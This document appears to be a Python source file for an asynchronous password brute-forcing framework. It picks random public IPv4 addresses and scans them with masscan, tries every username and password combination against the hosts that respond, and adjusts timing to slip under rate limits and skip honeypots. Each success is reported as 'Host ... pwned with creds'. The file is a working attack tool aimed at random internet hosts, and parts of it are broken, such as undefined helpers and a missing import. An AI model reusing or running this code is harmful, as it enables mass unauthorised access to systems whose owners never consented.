from config import *
import asyncio
import aiohttp
import aiosocks
from threading import Lock
from aiosocks.connector import ProxyConnector, ProxyClientRequest
import __main__
import os
import logging
logging.basicConfig(level=logging.DEBUG)
import masscan

class SuperGlobal:
    def __getattr__(self, name):
        ret = __main__.__dict__.get(name)
        if ret == None:
            raise KeyError("No variable named {} in the global namespace".format(name))
        return ret
        
    def __setattr__(self, name, value):
        __main__.__dict__[name] = value
        
    def __delattr__(self, name):
        if name in __main__.__dict__.keys():
            del  __main__.__dict__[name]

def load_usernames(usernames):
    try:    un = open(usernames).readlines()
    except: un = usernames
    sg = SuperGlobal()
    try:
        sg._USERNAMES.extend([u.strip() for u in un])
    except:
        sg._USERNAMES = [u.strip() for u in un]
    return

def load_passwords(passwords):
    global _PASSWORDS
    try:    pw = open(passwords).readlines()
    except: pw = passwords
    sg = SuperGlobal()
    try:
        sg._PASSWORDS.extend([p.strip() for p in pw])
    except:
        sg._PASSWORDS = [p.strip() for p in pw]
    return

class Credential:
    def __init__(self,username,password):
        self.u = username
        self.p = password
    
    def __repr__(self):
        return str(self.u) + ":" + str(self.p)

class LoginDB:
    def __init__(self,users_first=False):
        sg = SuperGlobal()
        self.lock = Lock()
        try:
            self.usernames = sg._USERNAMES
        except:
            sg._USERNAMES = []
            self.usernames = sg._USERNAMES
        try:
            self.passwords = sg._PASSWORDS
        except:
            sg._PASSWORDS = []
            self.passwords = sg._PASSWORDS
        self.users_first = users_first
        self.gen = self.gen_all_combos()
        self.current_login = None

    def username(self):
        if self.current_login == None:
            next(self)
        return self.current_login.u

    def password(self):
        if self.current_login == None:
            next(self)
        return self.current_login.p

    def __next__(self):
        if not len(self.usernames) or not len(self.passwords):
            raise Exception("Either no usernames or no passwords. Use load_usernames() and load_passwords().")
        self.lock.acquire()
        try:
            self.current_login = next(self.gen)
        except StopIteration:
            self.current_login = Credential(None,None)
        ret = Credential(self.current_login.u,self.current_login.p)
        self.lock.release()
        return ret

    def load_logins(self,usernames,passwords):
        self.load_usernames(usernames)
        self.load_passwords(passwords)

    def gen_all_combos(self):
        if self.users_first:
            for p in self.passwords:
                for u in self.usernames:
                    yield Credential(u,p)
        else:
            for u in self.usernames:
                for p in self.passwords:
                    yield Credential(u,p)

    def random_login(self,chars=8):
        u = os.urandom((chars+1)//2).hex()[:chars]
        p = os.urandom((chars+1)//2).hex()[:chars]
        return Credential(u,p)

class AbstractSessionManager:
    def __init__(self):
        self.unused = []
        self.in_use = {}
    
    def acquire(self,cred):
        if cred in self.in_use.keys():
            raise Exception("We shouldn't be acquiring a session twice for the same login attempt.")
        if len(self.unused):
            self.in_use[cred] = self.unused.pop(0)
        else:
            self.in_use[cred] = self.make_session()
        return self.in_use[cred]
    
    def release(self,cred):
        if cred not in self.in_use.keys():
            raise Exception("Tried to release a session twice.")
        self.unused.append(self.in_use[cred])
        del self.in_use[cred]
    
    # This needs to make and return a new session object that will hold
    # open a transport-layer session between the client and the server.
    # This session will remain open until the end of the bruting.
    def make_session(self):
        raise NotImplemented("Needs to be implemented")
    
    # This needs to end the session created by make_session.
    def end_session(self,session):
        raise NotImplemented("Needs to be implemented")
    
    def __del__(self):
        for u in self.unused:
            self.end_session(u)
        for c,u in self.in_use:
            self.end_session(u)
        del self

class HTTPSessionManager(AbstractSessionManager):
    def __init__(self,proxy=None):
        self.proxy = proxy
        super(HTTPSessionManager,self).__init__()
    
    def make_session(self):
        if not self.proxy:
            return aiohttp.ClientSession()
        conn = ProxyConnector(remote_resolve=True)
        try:
            return aiohttp.ClientSession(connector=conn, request_class=ProxyClientRequest)
        except aiohttp.ClientProxyConnectionError:
            raise # connection problem
        except aiohttp.ClientConnectorError:
            raise # ssl error, certificate error, etc
        except aiosocks.SocksError:
            raise # communication problem
    
    def end_session(self,session):
        session.__exit__()

class HostDB:
    def __init__(self):
        self.hosts = []
    
    def add(self,h):
        self.hosts.append(h)
    
    def remove(self,h):
        self.hosts.remove(h)
    
    def cull_nonresponsive(self):
        remove = []
        for h in self.hosts:
            if h.nonresponsive:
                logging.debug("culling {}".format(h.address))
                remove.append(h)
        for r in remove:
            self.hosts.remove(r)
    
    def masscan_test_up(self,ips_file,port_num,timeout,rate=50000):
        global results,callback_result
        mas = masscan.PortScanner()
        argstr = "-iL {} --rate {} --connection-timeout {}".format(ips_file,rate,timeout)
        if os.name == "nt":
            argstr += " --sendq"
        print("scanning...")
        mas.scan(hosts=None,ports=str(port_num),arguments=argstr)
        return mas.all_hosts
    
    def add_random_hosts(self,hostclass,num_hosts):
        if os.name == "nt":
            tmpfile = os.path.expandvars("%temp%\\tmp_ips.txt").replace("\\","\\\\")
        else:
            tmpfile = "/tmp/ips.txt"
        success = [h for h in self.hosts]
        r = lambda: int.from_bytes(os.urandom(1),byteorder='big')
        while len(success) < num_hosts:
            needmore = num_hosts-len(success)
            needmore = needmore if needmore < 128 else 128
            num_ips = int(hostclass.alive_ratio*needmore)
            print("starting masscan with {} ips...".format(num_ips))
            with open(tmpfile,"w") as f:
                while num_ips > 0:
                    first = r()
                    if first not in [0,10,100,127,169,172,192] and first < 224:
                        f.write("{}.{}.{}.{}\n".format(first,r(),r(),r()))
                        num_ips -= 1
            up_ips = self.masscan_test_up(tmpfile,hostclass.port_num,hostclass.max_wait)
            logging.debug("ips found: "+str(up_ips))
            success.extend([hostclass(ip) for ip in up_ips])
            logging.info("found {} hosts so far, need {} more...".format(len(success),num_hosts-len(success)))
        for h in success:
            self.hosts.append(h)

class Host:
    def __lt__(self,other):
        if self.solved or self.nosolution or self.nonresponsive:
            return float("inf")
        return self._last_access+self.wait+self._network_noise < other._last_access+other.wait
    
    def _raise_wait(self):
        if self.ratelimited:
            if self.wait == MAX_WAIT_BW_LOGINS:
                self.nonresponsive = True
            elif self.wait * 2 < MAX_WAIT_BW_LOGINS:
                self._oldwait,self.wait = (self.wait,self.wait * 2)
            else:
                self._oldwait,self.wait = (self.wait,MAX_WAIT_BW_LOGINS)
        self.ratelimited = False
        return self.wait
    
    def _hone_in_wait(self):
        diff = abs(self.wait-self._oldwait)
        if self.ratelimited:
            self._oldwait,self.wait = (self.wait,self.wait+diff/2)
        else:
            self._safewait = self.wait
            self._oldwait,self.wait = (self.wait,self.wait-diff/2)
        self.ratelimited = False
        return self.wait
    
    def __init__(self,address,proxy=None):
        self.solved = False
        self.nosolution = False
        self.nonresponsive = False
        self.ratelimited = False
        self.alive = True
        
        try:
            self.wait = self.default_wait
        except:
            self.wait = DEFAULT_WAIT_BW_LOGINS
        sg = SuperGlobal()
        try:
            sg._LOGINDBS
        except:
            sg._LOGINDBS = {}
        if address not in sg._LOGINDBS.keys():
            sg._LOGINDBS[address] = LoginDB()
        self.logindb = sg._LOGINDBS[address]
        
        self._last_access = 0
        self._accesslock = Lock()
        self._first_run = True
        self._oldwait = 0
        self._network_noise = 0.03
        self.address = address
        self.proxy = proxy
        self.session_manager = self.new_session_manager()
        self.loop = None
    
    def is_alive(self):
        if not self._first_run:
            return not self.nonresponsive
        self._first_run = False
        if self.login(*self.logindb.random_login()) not in [0,1]:
            self.nonresponsive = True
            return False
        return True
    
    # returns:
    #    None for an unsuccessful login
    #    False for "stop considering me"
    #    a dictionary with successful login creds on success
    async def _dologin(self,random=False):
        if self.solved or self.nonresponsive or self.nosolution:
            return (self,None)
        if random:
            cred = self.logindb.random_login()
        else:
            cred = next(self.logindb)
        if None in (cred.u,cred.p):
            #self.nosolution = True
            return (self,None)
        
        #auth5 = aiosocks.Socks5Auth('proxyuser1', password='pwd')
        ret = await self.login(cred)
        
        if ret not in [0,1,2,3]:
            raise ValueError("Output of login FSM should be 0, 1, 2, or 3, got {}".format(ret))
        
        try:
            if ret == 0:
                self.ratelimited = False
                self.solved = True
                #future.set_result((self,cred))
                return (self,cred)
            if ret == 1:
                self.ratelimited = False
                #next(self.logindb)
                #future.set_result((self,None))
                return (self,None)
            if ret == 2:
                self.ratelimited = True
                self._hone_in_wait()
                #future.set_result((self,None))
                return (self,None)
            if ret == 3:
                self.nonresponsive = True
                #future.set_result((self,None))
                return (self,None)
        finally:
            if self._first_run:
                self.alive = ret in [0,1]
                self._first_run = False
    
    async def login(self,cred):
        raise NotImplemented("login method needs implemented")

class HTTPHost(Host):

    # The port number to connect to.
    port_num = 80

    # Often hosts limit the rate at which you can try logging in to
    # the server. The Bruter class will attempt to optimize this value
    # automatically. The default ratelimiting waiting period is set
    # to 1 second, but if you have a better guess for the ratelimiting
    # wait period, set this value to your better guess. For instance,
    # if you know that each login attempt blocks you from attempting
    # another login for 10 seconds, set this value to 10 ; or, if you
    # know that the server does not rate-limit at all, set it to 0.
    default_wait = 1
    
    # Each host will try to find the optimal rate at which to brute-
    # force password attempmts. This variable represents the largest
    # time, in seconds, that you find acceptable between login attempts.
    max_wait = 3
    
    # Each type of host has a frequency of appearing in a set of
    # random IPs. For instance, for FTP hosts, approximately
    # one in every 250 randomly generated IP addresses has an
    # open FTP port.
    alive_ratio = 100
    
    # Not every open port necessarily has an application listening
    # on it. For instance, with FTP ports, approximately every other
    # open FTP port does not respond to connections.
    listening_ratio = 1
    
    # If a new transport-layer session is opened for every request sent
    # to the host, then the bruting becomes very very inefficient. This
    # function should return an instance of the Session Manager that you
    # want the login function to use. The Session Manager returns sessions
    # which the login function uses to send data to/from.
    def new_session_manager(self):
        return HTTPSessionManager(self.proxy)

class Bruter:
    
    def __init__(self):
        self.hostdb = HostDB()
        self.solutions = {}
    
    def load_hosts_from_list(self,hostlist):
        for host in hostlist:
            self.hostdb.add(host)
        self.hostdb.cull_nonresponsive()
    
    def load_hosts_by_address(self,hostclass,addrlist):
        self.load_hosts_from_list([hostclass(addr) for addr in addrlist])

    def random_hosts(self,hostclass,num_hosts):
        finalhosts = HostDB()
        for h in self.hostdb.hosts:
            finalhosts.add(h)
        self.hostdb = HostDB()
        #n = (num_hosts-self.hostdb.num_hosts())*hostclass.listening_ratio
        self.hostdb.add_random_hosts(hostclass,num_hosts)
        print([host.address for host in self.hostdb.hosts])
        time.sleep(1)
        #self.hostdb.cull_nonresponsive()
        #self.optimize()
        for host in self.hostdb.hosts:
            finalhosts.add(host)
        self.hostdb = finalhosts

    def _fine_tune_wait(self,iterations):
        for i in range(iterations):
            logging.info("...iteration {}...".format(i))
            for host in self.hostdb.hosts:
                host._hone_in_wait()
                logging.debug("{} - changing wait from {} to {}"
                             .format(host.address,host._oldwait,host.wait))
            for result in pwn_generator(self.hostdb,"_dologin",True,duplicity=35):
                pass
            time.sleep(MAX_WAIT_BW_LOGINS)
        for host in self.hostdb.hosts:
            host.wait = host._safewait if host.ratelimited else host.wait

    def _find_safe_wait(self):
        first = True
        while True in [h.ratelimited for h in self.hostdb.hosts] or first:
            first = False
            for host,result in pwn_generator(self.hostdb,"_dologin",True,duplicity=35):
                pass
            for h in self.hostdb.hosts:
                h._raise_wait()
            maxwait = max(h.wait for h in self.hostdb.hosts)
            logging.info("raising some hosts to a max wait of {:.3f}s".format(maxwait))
            time.sleep(MAX_WAIT_BW_LOGINS)
    
    def _log_wait_time_statistics(self):
        waits = {}
        for host in self.hostdb.hosts:
            if host.wait not in waits.keys():
                waits[host.wait] = 1
            else:
                waits[host.wait] += 1
        logging.info("Wait time statistics:")
        for w in sorted(waits.keys()):
            logging.info("   {:.3f} : {:.1f}%".format(float(w),100*waits[w]/self.hostdb.num_hosts()))
        for host in self.hostdb.hosts:
            logging.debug("{} : {}".format(host.address,host.wait))
    
    def optimize(self,iterations=3):
        logging.info("[+] Starting automatic optimization.")
        for host in self.hostdb.hosts:
            logging.debug("{} : {}".format(host.address,host.wait))
        self.hostdb.cull_nonresponsive()
        logging.info("[+] Found {} responsive hosts.".format(self.hostdb.num_hosts()))
        logging.info("[+] Finding a safe wait time for each host.")
        self._find_safe_wait()
        self._log_wait_time_statistics()
        logging.info("[+] Success. Fine tuning the wait time for each host.")
        self._log_wait_time_statistics()
        self._fine_tune_wait(iterations)
        avg = sum([h.wait for h in self.hostdb.hosts])/self.hostdb.num_hosts()
        logging.info("[+] Automatic optimization complete. Average wait time: {:.2f}".format(avg))
        self._log_wait_time_statistics()
        for host in self.hostdb.hosts:
            logging.debug("{} : {}".format(host.address,host.wait))
        for h,l in self.solutions.items():
            logging.info("Removing host {} (Honeypot detected)".format(h.address))
            self.hostdb.remove(h)
        self.solutions = {}
    
    async def process_login(self,host):
        host,result = await host._dologin()
        if result:
            success_str = "Host {} pwned with creds {}:{}"
            success_str = success_str.format(host.address,result.u,result.p)
            if host.proxy:
                success_str += " (proxy {})".format(host.proxy)
            print(success_str)
            self.solutions[host] = result
        elif host.nosolution:
            raise Exception("No solution found.")
    
    async def caller(self,host):
        while True:
            await asyncio.sleep(host.wait)
            #future = asyncio.Future()
            asyncio.ensure_future(self.process_login(host))
            #future.add_done_callback(self.got_result)
            if host.solved or host.nonresponsive or host.nosolution:
                break
    
    async def monitor(self,loop):
        while True:
            await asyncio.sleep(1)
            breakflag = True
            for h in self.hostdb.hosts:
                if not h.solved:
                    breakflag = False
            if breakflag:
                break
        loop.stop()
    
    def exception_handler(self,loop,context):
        raise Exception(str(context))
    
    def brute(self):
        if os.name == "nt":
            loop = asyncio.ProactorEventLoop()
            loop.set_exception_handler(self.exception_handler)
            asyncio.set_event_loop(loop)
        else:
            loop = asyncio.get_event_loop()
        asyncio.ensure_future(self.monitor(loop))
        for h in self.hostdb.hosts:
            asyncio.ensure_future(self.caller(h))
        loop.run_forever()


























